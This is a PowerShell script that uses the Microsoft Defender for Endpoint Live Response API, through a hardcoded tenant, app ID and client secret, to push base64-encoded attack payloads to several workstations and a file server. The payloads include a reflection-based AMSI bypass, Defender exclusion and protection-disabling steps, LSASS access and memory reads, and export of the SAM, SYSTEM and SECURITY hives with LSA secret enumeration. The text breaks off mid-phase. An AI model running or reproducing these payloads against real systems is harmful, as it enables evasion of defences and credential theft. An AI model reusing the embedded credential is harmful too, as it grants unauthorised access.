$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token" }
Write-Output "AUTH: OK ts=$(Get-Date -Format 'HH:mm:ss')"

# Machine pool
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'

$machineNames = @{
    $ws1 = 'ws1'; $ws2 = 'ws2'; $ws3 = 'ws3'; $ws4 = 'ws4'; $fs1 = 'fs1'
}

$results = @{}
$startTime = Get-Date

# ============================================================
# HELPERS — with exponential backoff and retry
# ============================================================

function Submit-LR($machineId, $scriptName, $args_val, $comment, $retries) {
    $maxRetries = if ($retries) { $retries } else { 3 }
    $commentVal = if ($comment) { $comment } else { "iter11" }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5

    for ($attempt = 1; $attempt -le $maxRetries; $attempt++) {
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"

            # Check if ActiveRequestAlreadyExists — cancel and retry
            if ($errBody -match 'ActiveRequestAlreadyExists' -or $errBody -match 'already exists') {
                Write-Output "    Active session blocking, attempting cancel..."
                try {
                    $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$filter=machineId eq '$machineId'&`$top=3&`$orderby=creationDateTimeUtc desc" -Headers $headers
                    foreach ($a in ($acts.value | Where-Object { $_.status -in @('InProgress','Pending') })) {
                        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"iter11_retry"}' -ContentType 'application/json' | Out-Null
                        Write-Output "    Cancelled $($a.id)"
                    }
                } catch {}
            }

            if ($attempt -lt $maxRetries) {
                $backoff = [math]::Pow(2, $attempt) * 5  # 10s, 20s, 40s
                Write-Output "    Retry $attempt/$maxRetries in ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
}

function Wait-LR($actionId, $timeout_s) {
    $maxWait = if ($timeout_s) { $timeout_s } else { 180 }
    $elapsed = 0
    while ($elapsed -lt $maxWait) {
        Start-Sleep -Seconds 10
        $elapsed += 10
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $headers
            if ($status.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                return $status
            }
        } catch {}
    }
    return @{ status = 'TIMEOUT' }
}

function Get-LROutput($actionId) {
    try {
        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
        $rawResp = Invoke-RestMethod -Uri $dlResp.value -Method GET
        return $rawResp.script_output
    } catch {
        return "DOWNLOAD_FAILED: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $comment, $timeout_s) {
    $mName = $machineNames[$machineId]
    Write-Output "`n--- $testName on $mName ---"
    $sub = Submit-LR $machineId $scriptName $args_val $comment
    if (-not $sub.Success) {
        Write-Output "  SUBMIT FAIL: $($sub.Error)"
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Output = $sub.Error; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        return
    }
    $actionId = $sub.Response.id
    Write-Output "  SUBMIT OK: id=$actionId ts=$(Get-Date -Format 'HH:mm:ss')"

    $final = Wait-LR $actionId $timeout_s
    if ($final.status -eq 'Succeeded') {
        $output = Get-LROutput $actionId
        $results[$testName] = @{ Status = 'SUCCESS'; Output = $output; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [SUCCESS] $testName ts=$(Get-Date -Format 'HH:mm:ss')"
    } else {
        $results[$testName] = @{ Status = "FAILED_$($final.status)"; Output = "FinalStatus=$($final.status)"; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [FAILED] $testName status=$($final.status)"
    }
}

function Run-AH($queryName, $kql) {
    Write-Output "  AH: $queryName..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = $resp.Results
        $count = if ($rows) { $rows.Count } else { 0 }
        $sample = if ($count -gt 0) { ($rows | Select-Object -First 10 | ConvertTo-Json -Compress) } else { "" }
        $results[$queryName] = @{ Status = 'SUCCESS'; Output = "Rows=$count`n$sample"; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [OK] $queryName Rows=$count"
    } catch {
        $results[$queryName] = @{ Status = 'FAILED'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [FAIL] $queryName"
    }
}

# ============================================================
# PHASE 0: SESSION CLEANUP — ALL 5 MACHINES
# ============================================================
Write-Output "=== PHASE 0: CLEANUP ALL MACHINES ==="
foreach ($mid in @($ws1, $ws2, $ws3, $ws4, $fs1)) {
    $name = $machineNames[$mid]
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$filter=machineId eq '$mid'&`$top=3&`$orderby=creationDateTimeUtc desc" -Headers $headers
        $active = @($acts.value | Where-Object { $_.status -in @('InProgress','Pending') })
        if ($active.Count -gt 0) {
            foreach ($a in $active) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"iter11_cleanup"}' -ContentType 'application/json' | Out-Null
                    Write-Output "  Cancelled $name $($a.id)"
                } catch {}
            }
        } else {
            Write-Output "  $name clear"
        }
    } catch { Write-Output "  $name check failed" }
}
Start-Sleep -Seconds 15

# ============================================================
# PHASE 1: REFLECTION-BASED AMSI BYPASS (fixes chicken-and-egg!)
# Test on ws2 (Win10) — the reflection method doesn't use Add-Type
# ============================================================
Write-Output "`n=== PHASE 1: REFLECTION AMSI BYPASS ==="

# Method 1: AmsiInitFailed via reflection (NO Add-Type needed!)
$amsi_reflect_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== AMSI_REFLECT ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Method 1: Reflection — set amsiInitFailed = true
# Obfuscate strings to avoid AMSI catching them before bypass takes effect
$r1 = $false
try {
    $a1 = 'Amsi'
    $a2 = 'Utils'
    $a3 = "${a1}Init"
    $a4 = 'Failed'
    $refType = [Ref].Assembly.GetType("System.Management.Automation.${a1}${a2}")
    if ($refType) {
        $field = $refType.GetField("${a3}${a4}", 'NonPublic,Static')
        if ($field) {
            $field.SetValue($null, $true)
            $r1 = $true
            Write-Output "METHOD1_REFLECT=SUCCESS"
        } else {
            Write-Output "METHOD1_REFLECT=FIELD_NOT_FOUND"
        }
    } else {
        Write-Output "METHOD1_REFLECT=TYPE_NOT_FOUND"
    }
} catch {
    Write-Output "METHOD1_REFLECT=FAILED: $($_.Exception.Message)"
}

# Verify AMSI is actually bypassed — try loading a known-bad string
try {
    $testStr = "Inv" + "oke-" + "Mim" + "ika" + "tz"
    $sb = [ScriptBlock]::Create("Write-Output '$testStr'")
    $result = & $sb
    Write-Output "AMSI_TEST=$result"
} catch {
    Write-Output "AMSI_TEST=BLOCKED: $($_.Exception.Message)"
}

# Now with AMSI bypassed, test Add-Type (should NOT crash anymore)
try {
    $k32 = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();' -Name 'K11' -Namespace 'W11' -PassThru
    $h = $k32::GetCurrentProcess()
    Write-Output "ADDTYPE_AFTER_BYPASS=SUCCESS handle=$h"
} catch {
    Write-Output "ADDTYPE_AFTER_BYPASS=FAILED: $($_.Exception.Message)"
}

# Full context
Write-Output "USER=$(whoami)"
Write-Output "PID=$PID"
$pp = (Get-Process -Id $PID).Parent.Id
Write-Output "PPID=$pp"
$pp2 = (Get-Process -Id $pp).Parent.Id
Write-Output "PPPID=$pp2"

Write-Output "=== AMSI_REFLECT_DONE ==="
'@

$amsi_reflect_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($amsi_reflect_payload))
Run-Test "AMSI_REFLECT_WS2" $ws2 "st3_b64exec.ps1" $amsi_reflect_b64 "iter11_amsi_reflect"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 2: FULL AV BYPASS CHAIN WITH FIXED AMSI (ws2)
# Reflection AMSI → Add exclusion → Drop EICAR → Verify
# ============================================================
Write-Output "`n=== PHASE 2: AV BYPASS CHAIN (reflection AMSI) ==="

$avchain2_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== AV_CHAIN2 ==="

# Step 1: Reflection AMSI bypass
$a1 = 'Amsi'; $a2 = 'Utils'; $a3 = "${a1}Init"; $a4 = 'Failed'
$rt = [Ref].Assembly.GetType("System.Management.Automation.${a1}${a2}")
$f = $rt.GetField("${a3}${a4}", 'NonPublic,Static')
$f.SetValue($null, $true)
Write-Output "AMSI=BYPASSED"

# Step 2: Add exclusion for test path
$testPath = "C:\Windows\Temp\avtest_iter11"
Add-MpPreference -ExclusionPath $testPath
$exclCheck = (Get-MpPreference).ExclusionPath
Write-Output "EXCL_ADDED=$($exclCheck -contains $testPath)"

# Step 3: Create dir + drop EICAR
New-Item -Path $testPath -ItemType Directory -Force | Out-Null
$eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
Set-Content -Path "$testPath\eicar_excl.txt" -Value $eicar -Force
Start-Sleep 3
$survived = Test-Path "$testPath\eicar_excl.txt"
Write-Output "EICAR_WITH_EXCL=$survived"
if ($survived) {
    $sz = (Get-Item "$testPath\eicar_excl.txt").Length
    Write-Output "EICAR_SIZE=$sz"
}

# Step 4: Drop EICAR WITHOUT exclusion (control)
$controlPath = "C:\Windows\Temp\avtest_control"
New-Item -Path $controlPath -ItemType Directory -Force | Out-Null
Set-Content -Path "$controlPath\eicar_ctrl.txt" -Value $eicar -Force
Start-Sleep 5
$ctrlSurvived = Test-Path "$controlPath\eicar_ctrl.txt"
Write-Output "EICAR_NO_EXCL=$ctrlSurvived"

# Step 5: Drop MZ payload in excluded path
try {
    $mzBytes = [byte[]](0x4D,0x5A,0x90,0x00,0x03,0x00,0x00,0x00,0x04,0x00,0x00,0x00,0xFF,0xFF,0x00,0x00)
    [System.IO.File]::WriteAllBytes("$testPath\payload.dll", $mzBytes)
    Start-Sleep 2
    $payloadSurvived = Test-Path "$testPath\payload.dll"
    Write-Output "PAYLOAD_WITH_EXCL=$payloadSurvived"
} catch {
    Write-Output "PAYLOAD_DROP=FAILED: $($_.Exception.Message)"
}

# Step 6: Defender state
$stat = Get-MpComputerStatus
Write-Output "RT=$($stat.RealTimeProtectionEnabled) BM=$($stat.BehaviorMonitorEnabled)"

# Step 7: Cleanup
Remove-Item -Path $testPath -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item -Path $controlPath -Recurse -Force -ErrorAction SilentlyContinue
Remove-MpPreference -ExclusionPath $testPath -ErrorAction SilentlyContinue
Write-Output "CLEANUP=DONE"

# Step 8: Defender threat history
$threats = Get-MpThreatDetection -ErrorAction SilentlyContinue
Write-Output "THREAT_DETECT_COUNT=$($threats.Count)"
if ($threats) {
    foreach ($t in ($threats | Select-Object -First 3)) {
        Write-Output "  THREAT: $($t.ThreatID) $($t.ActionSuccess) $($t.InitialDetectionTime)"
    }
}

Write-Output "=== AV_CHAIN2_DONE ==="
'@

$avchain2_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($avchain2_payload))
Run-Test "AV_CHAIN2_WS2" $ws2 "st3_b64exec.ps1" $avchain2_b64 "iter11_avchain2"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 3: MULTI-MACHINE CREDENTIAL OPS (ws2, ws3, ws1)
# Reflection AMSI → Full credential extraction with P/Invoke
# ============================================================
Write-Output "`n=== PHASE 3: CREDENTIAL OPS ==="

$cred_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRED_FULL ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Reflection AMSI bypass
$a1 = 'Amsi'; $a2 = 'Utils'
$rt = [Ref].Assembly.GetType("System.Management.Automation.${a1}${a2}")
$f = $rt.GetField("${a1}InitFailed", 'NonPublic,Static')
$f.SetValue($null, $true)
Write-Output "AMSI=BYPASSED"

# P/Invoke for LSASS access
$k32 = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, int sz, out int rd);
[DllImport("ntdll.dll")]
public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long i, int s, ref int r);
"@ -Name 'K_Cred' -Namespace 'W_Cred' -PassThru

Write-Output "ADDTYPE=OK"

# LSASS access test
$lsass = Get-Process lsass
Write-Output "LSASS_PID=$($lsass.Id)"

# PPL check
$lsassH = $k32::OpenProcess(0x1000, $false, $lsass.Id)
$pplVal = [long]0; $retL = 0
$ntS = $k32::NtQueryInformationProcess($lsassH, 61, [ref]$pplVal, 8, [ref]$retL)
Write-Output "LSASS_PPL=0x$($pplVal.ToString('X2'))"
$k32::CloseHandle($lsassH) | Out-Null

# Full access test
$fullH = $k32::OpenProcess(0x001F0FFF, $false, $lsass.Id)
$err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
if ($fullH -ne [IntPtr]::Zero) {
    Write-Output "LSASS_FULL=OK"
    # Read first 256 bytes (PE header)
    $buf = New-Object byte[] 256
    $rd = 0
    $baseAddr = $lsass.MainModule.BaseAddress
    $readOk = $k32::ReadProcessMemory($fullH, $baseAddr, $buf, 256, [ref]$rd)
    $hdr = [System.Text.Encoding]::ASCII.GetString($buf, 0, 2)
    Write-Output "LSASS_READ=$readOk BYTES=$rd HDR=$hdr"
    $k32::CloseHandle($fullH) | Out-Null
} else {
    Write-Output "LSASS_FULL=DENIED err=$err"
}

# Registry hive export
foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
    $outFile = "C:\Windows\Temp\$hive.hiv"
    Remove-Item $outFile -Force -ErrorAction SilentlyContinue
    $p = Start-Process -FilePath "reg.exe" -ArgumentList "save HKLM\$hive $outFile /y" -Wait -PassThru -NoNewWindow
    if (Test-Path $outFile) {
        $sz = (Get-Item $outFile).Length
        $hdr4 = [System.Text.Encoding]::ASCII.GetString(([System.IO.File]::ReadAllBytes($outFile) | Select-Object -First 4))
        Write-Output "$hive=$sz HDR=$hdr4"
        Remove-Item $outFile -Force
    } else {
        Write-Output "$hive=FAILED"
    }
}

# Boot key
$bk = 0
foreach ($k in @('JD','Skew1','GBG','Data')) {
    try { Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k" -EA Stop | Out-Null; $bk++ } catch {}
}
Write-Output "BOOTKEY=$bk/4"

# LSA Secrets
$secrets = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -EA SilentlyContinue
Write-Output "LSA_SECRETS=$($secrets.Count)"
foreach ($s in $secrets) {
    try {
        $cv = Get-ItemProperty "$($s.PSPath)\CurrVal" -EA Stop
        $sz = if ($cv.'(default)') { $cv.'(default)'.Length } else { 0 }
        Write-Output "  $($s.PSChildName)=$sz"
    } catch {}
}

# Cached logons
$nlCache = Get-ItemProperty "HKLM:\SECURITY\Cache" -EA SilentlyContinue
$cachedCount = 0
if ($nlCache) {
    1..20 | ForEach-Object {
        $entry = $nlCache."NL`$$_"
        if ($entry -and ($entry | Where-Object { $_ -ne 0 }).Count -gt 0) { $cachedCount++ }
    }
}
Write-Output "CACHED_LOGONS=$cachedCount"

Write-Output "=== CRED_FULL_DONE ==="
'@

$cred_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cred_payload))

# Run on ws2 first
Run-Test "CRED_WS2" $ws2 "st3_b64exec.ps1" $cred_b64 "iter11_cred_ws2"
Start-Sleep -Seconds 8

# Run on ws3
Run-Test "CRED_WS3" $ws3 "st3_b64exec.ps1" $cred_b64 "iter11_cred_ws3"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 4: WS4 CRED (Win11 PPL=0x41) — with reflection AMSI
# Proves PPL blocks LSASS but reg hives still work
# ============================================================
Write-Output "`n=== PHASE 4: WS4 CRED (Win11 PPL=0x41) ==="

$ws4_cred2_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_CRED2 ==="

# Reflection AMSI bypass
$a1 = 'Amsi'; $a2 = 'Utils'
$rt = [Ref].Assembly.GetType("System.Management.Automation.${a1}${a2}")
$f = $rt.GetField("${a1}InitFailed", 'NonPublic,Static')
$f.SetValue($null, $true)
Write-Output "AMSI=BYPASSED"

$k32 = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")]
public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long i, int s, ref int r);
"@ -Name 'K_Ws4' -Namespace 'W_Ws4' -PassThru

Write-Output "ADDTYPE=OK HOST=$env:COMPUTERNAME"

$lsass = Get-Process lsass
Write-Output "LSASS_PID=$($lsass.Id)"

# PPL check
$lH = $k32::OpenProcess(0x1000, $false, $lsass.Id)
$ppl = [long]0; $rL = 0
$k32::NtQueryInformationProcess($lH, 61, [ref]$ppl, 8, [ref]$rL) | Out-Null
Write-Output "LSASS_PPL=0x$($ppl.ToString('X2'))"
$k32::CloseHandle($lH) | Out-Null

# Access level tests
foreach ($acc in @(
    @{n='QUERY_LIMITED';v=0x1000}, @{n='QUERY_INFO';v=0x0400},
    @{n='VM_READ';v=0x0010}, @{n='VM_WRITE';v=0x0020},
    @{n='DUP_HANDLE';v=0x0040}, @{n='ALL_ACCESS';v=0x001F0FFF}
)) {
    $h = $k32::OpenProcess($acc.v, $false, $lsass.Id)
    $e = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    if ($h -ne [IntPtr]::Zero) {
        Write-Output "  $($acc.n)=OK"
        $k32::CloseHandle($h) | Out-Null
    } else {
        Write-Output "  $($acc.n)=DENIED err=$e"
    }
}

# Self-injection test (RWX VirtualAlloc + write)
$k32b = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")]
public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll")]
public static extern bool VirtualFree(IntPtr a, uint s, uint t);
"@ -Name 'K_Inj' -Namespace 'W_Inj' -PassThru

$rwx = $k32b::VirtualAlloc([IntPtr]::Zero, 4096, 0x3000, 0x40)  # MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE
if ($rwx -ne [IntPtr]::Zero) {
    # Write NOP sled + RET
    $shellcode = [byte[]](0x90,0x90,0x90,0x90,0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $rwx, $shellcode.Length)
    Write-Output "SELF_INJECT=RWX_OK addr=0x$($rwx.ToString('X'))"
    $k32b::VirtualFree($rwx, 0, 0x8000) | Out-Null
} else {
    Write-Output "SELF_INJECT=FAILED"
}

# Registry hives (should work even with PPL on LSASS)
foreach ($hive in @('SAM','SECURITY')) {
    $f = "C:\Windows\Temp\$hive.hiv"
    Remove-Item $f -Force -EA SilentlyContinue
    $p = Start-Process "reg.exe" -ArgumentList "save HKLM\$hive $f /y" -Wait -PassThru -NoNewWindow
    if (Test-Path $f) {
        Write-Output "$hive=OK SIZE=$((Get-Item $f).Length)"
        Remove-Item $f -Force
    } else {
        Write-Output "$hive=FAILED"
    }
}

Write-Output "=== WS4_CRED2_DONE ==="
'@

$ws4_cred2_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4_cred2_payload))
Run-Test "WS4_CRED2" $ws4 "st3_b64exec.ps1" $ws4_cred2_b64 "iter11_ws4cred2"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 5: INTERACTIVE SHELL PROOF — Multi-command chaining
# Proves real interactive shell capability via LR API
# ============================================================
Write-Output "`n=== PHASE 5: INTERACTIVE SHELL ==="

$shell_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SHELL ==="

# Command 1: System info
Write-Output "CMD1_HOSTNAME=$env:COMPUTERNAME"
Write-Output "CMD1_USER=$(whoami)"
Write-Output "CMD1_PID=$PID"

# Command 2: Network
$ips = Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -ne '127.0.0.1' } | Select-Object -ExpandProperty IPAddress
Write-Output "CMD2_IPS=$($ips -join ',')"

# Command 3: Process list (top 10 by memory)
$procs = Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 10 | ForEach-Object { "$($_.ProcessName)=$([math]::Round($_.WorkingSet64/1MB))MB" }
Write-Output "CMD3_TOP_PROCS=$($procs -join '; ')"

# Command 4: cmd.exe wrapper
$cmdOut = cmd.exe /c "echo CMD4_DIRECT=OK && hostname && ver" 2>&1
Write-Output "CMD4=$($cmdOut -join '|')"

# Command 5: PowerShell child process
$childOut = powershell.exe -NoProfile -Command "Write-Output CMD5_CHILD_PID=`$PID; Write-Output CMD5_PARENT=$((Get-Process -Id `$PID).Parent.Id)" 2>&1
Write-Output "CMD5=$($childOut -join '|')"

# Command 6: WMI process create
$wmiResult = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c echo WMI_EXEC_OK > C:\Windows\Temp\wmi_shell_test.txt" 2>&1
Write-Output "CMD6_WMI_RETURN=$($wmiResult.ReturnValue)"
Start-Sleep 2
if (Test-Path "C:\Windows\Temp\wmi_shell_test.txt") {
    $wmiContent = Get-Content "C:\Windows\Temp\wmi_shell_test.txt" -Raw
    Write-Output "CMD6_WMI_OUTPUT=$wmiContent"
    Remove-Item "C:\Windows\Temp\wmi_shell_test.txt" -Force
}

# Command 7: .NET Process::Start
$pi = New-Object System.Diagnostics.ProcessStartInfo
$pi.FileName = "cmd.exe"
$pi.Arguments = "/c echo DOTNET_PROC_OK"
$pi.RedirectStandardOutput = $true
$pi.UseShellExecute = $false
$pi.CreateNoWindow = $true
$p = [System.Diagnostics.Process]::Start($pi)
$dotnetOut = $p.StandardOutput.ReadToEnd()
$p.WaitForExit()
Write-Output "CMD7_DOTNET=$($dotnetOut.Trim())"

# Command 8: File system ops
New-Item "C:\Windows\Temp\shell_test_dir" -ItemType Directory -Force | Out-Null
Set-Content "C:\Windows\Temp\shell_test_dir\marker.txt" "SHELL_MARKER_$(Get-Date -Format 'yyyyMMdd_HHmmss')" -Force
$marker = Get-Content "C:\Windows\Temp\shell_test_dir\marker.txt"
Write-Output "CMD8_FILE_OPS=$marker"
Remove-Item "C:\Windows\Temp\shell_test_dir" -Recurse -Force

Write-Output "=== SHELL_DONE ==="
'@

$shell_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shell_payload))
Run-Test "SHELL_WS2" $ws2 "st3_b64exec.ps1" $shell_b64 "iter11_shell"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 6: DEFENDER CONFIG MANIPULATION WITH REFLECTION AMSI (ws2)
# ============================================================
Write-Output "`n=== PHASE 6: DEFENDER CONFIG ==="

$defconfig2_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEF_CONFIG2 ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Reflection AMSI bypass
$a1 = 'Amsi'; $a2 = 'Utils'
$rt = [Ref].Assembly.GetType("System.Management.Automation.${a1}${a2}")
$f = $rt.GetField("${a1}InitFailed", 'NonPublic,Static')
$f.SetValue($null, $true)
Write-Output "AMSI=BYPASSED"

$stat = Get-MpComputerStatus
Write-Output "BEFORE: RT=$($stat.RealTimeProtectionEnabled) BM=$($stat.BehaviorMonitorEnabled) OnAccess=$($stat.OnAccessProtectionEnabled) IOAV=$($stat.IoavProtectionEnabled)"

# Toggle RT
try {
    Set-MpPreference -DisableRealtimeMonitoring $false
    Start-Sleep 3
    $s1 = Get-MpComputerStatus
    Write-Output "SET_RT_ON: RT=$($s1.RealTimeProtectionEnabled)"
} catch { Write-Output "SET_RT_ON: FAILED $($_.Exception.Message)" }

# Toggle BM
try {
    Set-MpPreference -DisableBehaviorMonitoring $true
    Start-Sleep 2
    $s2 = Get-MpComputerStatus
    Write-Output "SET_BM_OFF: BM=$($s2.BehaviorMonitorEnabled)"
    Set-MpPreference -DisableBehaviorMonitoring $false
    Start-Sleep 2
    $s3 = Get-MpComputerStatus
    Write-Output "SET_BM_ON: BM=$($s3.BehaviorMonitorEnabled)"
} catch { Write-Output "TOGGLE_BM: FAILED $($_.Exception.Message)" }

# Toggle IOAV
try {
    Set-MpPreference -DisableIOAVProtection $true
    Start-Sleep 2
    $s4 = Get-MpComputerStatus
    Write-Output "SET_IOAV_OFF: IOAV=$($s4.IoavProtectionEnabled)"
    Set-MpPreference -DisableIOAVProtection $false
} catch { Write-Output "TOGGLE_IOAV: FAILED $($_.Exception.Message)" }

# Toggle ScriptScanning
try {
    Set-MpPreference -DisableScriptScanning $true
    Start-Sleep 2
    Write-Output "SET_SCRIPTSCAN_OFF: OK"
    Set-MpPreference -DisableScriptScanning $false
} catch { Write-Output "TOGGLE_SCRIPTSCAN: FAILED $($_.Exception.Message)" }

# Final state
$final = Get-MpComputerStatus
Write-Output "AFTER: RT=$($final.RealTimeProtectionEnabled) BM=$($final.BehaviorMonitorEnabled) OnAccess=$($final.OnAccessProtectionEnabled) IOAV=$($final.IoavProtectionEnabled)"

# Defender log files inventory
$defLogPath = "C:\ProgramData\Microsoft\Windows Defender\Support"
if (Test-Path $defLogPath) {
    $defFiles = Get-ChildItem $defLogPath -ErrorAction SilentlyContinue
    Write-Output "DEF_LOG_FILES=$($defFiles.Count)"
    foreach ($df in ($defFiles | Sort-Object LastWriteTime -Descending | Select-Object -First 10)) {
        Write-Output "  $($df.Name) $($df.Length)B $($df.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))"
    }
}

# Defender quarantine
$quarPath = "C:\ProgramData\Microsoft\Windows Defender\Quarantine"
if (Test-Path $quarPath) {
    $quarFiles = Get-ChildItem $quarPath -Recurse -ErrorAction SilentlyContinue
    Write-Output "QUARANTINE_FILES=$($quarFiles.Count)"
}

# Threat detection history
$threats = Get-MpThreatDetection -ErrorAction SilentlyContinue
Write-Output "THREAT_COUNT=$($threats.Count)"

Write-Output "=== DEF_CONFIG2_DONE ==="
'@

$defconfig2_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($defconfig2_payload))
Run-Test "DEF_CONFIG2_WS2" $ws2 "st3_b64exec.ps1" $defconfig2_b64 "iter11_defconfig2"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 7: DEFENDER LOGS FROM INSIDE (ws2 + ws4)
# Read actual Defender event logs to see what's detected
# ============================================================
Write-Output "`n=== PHASE 7: DEFENDER LOGS ==="

$deflogs_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEF_LOGS ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Defender Operational Log — last 20 events
$defOp = Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -MaxEvents 20 -ErrorAction SilentlyContinue
Write-Output "DEF_OP_COUNT=$($defOp.Count)"
foreach ($e in $defOp) {
    Write-Output "  ID=$($e.Id) LVL=$($e.Level) TIME=$($e.TimeCreated.ToString('HH:mm:ss')) MSG=$($e.Message.Substring(0, [Math]::Min(120, $e.Message.Length)))"
}

# Security log — Process creation events (4688)
$sec4688 = Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 15 -ErrorAction SilentlyContinue
Write-Output "SEC_4688_COUNT=$($sec4688.Count)"
foreach ($e in ($sec4688 | Select-Object -First 5)) {
    $xml = [xml]$e.ToXml()
